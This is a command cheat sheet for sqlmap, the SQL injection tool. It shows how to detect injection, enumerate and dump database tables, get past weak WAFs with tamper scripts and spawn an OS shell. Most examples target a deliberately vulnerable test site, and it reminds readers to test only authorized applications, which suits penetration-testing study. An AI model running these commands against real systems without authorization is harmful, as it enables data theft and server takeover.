# Introduction
+ SQLMap is an automatic SQL injection and database takeover tool, written in Python.
+ It detects and exploits a wide range of SQL injection flaws (boolean-based, time-based, error-based, UNION, stacked queries) against MySQL, PostgreSQL, MariaDB, MS SQL Server, Oracle, SQLite and more.
+ Once a vulnerable injection point is found it can enumerate databases, dump tables, read/write files and, in some cases, get an OS shell.

## Basic Syntax
```bash
$ sqlmap [options] -u <URL>
```

## Commands
1. **Help command for sqlmap:**
```bash
$ sqlmap --help
```

2. **Test a URL with GET parameters for SQL injection:**
```bash
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1"
```

3. **Test a URL parameter explicitly and enumerate databases:**
```bash
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -p cat --dbs
```

4. **Enumerate tables of a database:**
```bash
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acart --tables
```

5. **Dump all data of a table:**
```bash
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" -D acart -T artist --dump
```

6. **Test POST data from a login form:**
```bash
$ sqlmap -u "http://example.com/login.php" --data "username=admin&password=admin" --dbs
```

7. **Use a request saved from Burp/ZAP (cookie auth included):**
```bash
$ sqlmap -r request.txt --dbs
```

8. **Random user agent + tamper script to bypass weak WAFs:**
```bash
$ sqlmap -u "http://example.com/item.php?id=1" --random-agent --tamper=space2comment --dbs
```

9. **Batch mode — answer prompts automatically (no interaction):**
```bash
$ sqlmap -u "http://testphp.vulnweb.com/listproducts.php?cat=1" --batch --dbs
```

10. **Try to spawn an OS shell (needs HIGH privilege / writable path):**
```bash
$ sqlmap -u "http://example.com/page.php?id=1" --os-shell
```

## Notes
+ Only test web applications you are authorized to test — sqlmap can modify data.
+ `-p` limits the parameters tested, `--risk=1`, `--level=1` (defaults up to 3/5) control how aggressive the tests are.
+ On Arch, install `sqlmap` (pacman) or `yay -S sqlmap`; also available from git: `sqlmapproject/sqlmap`.
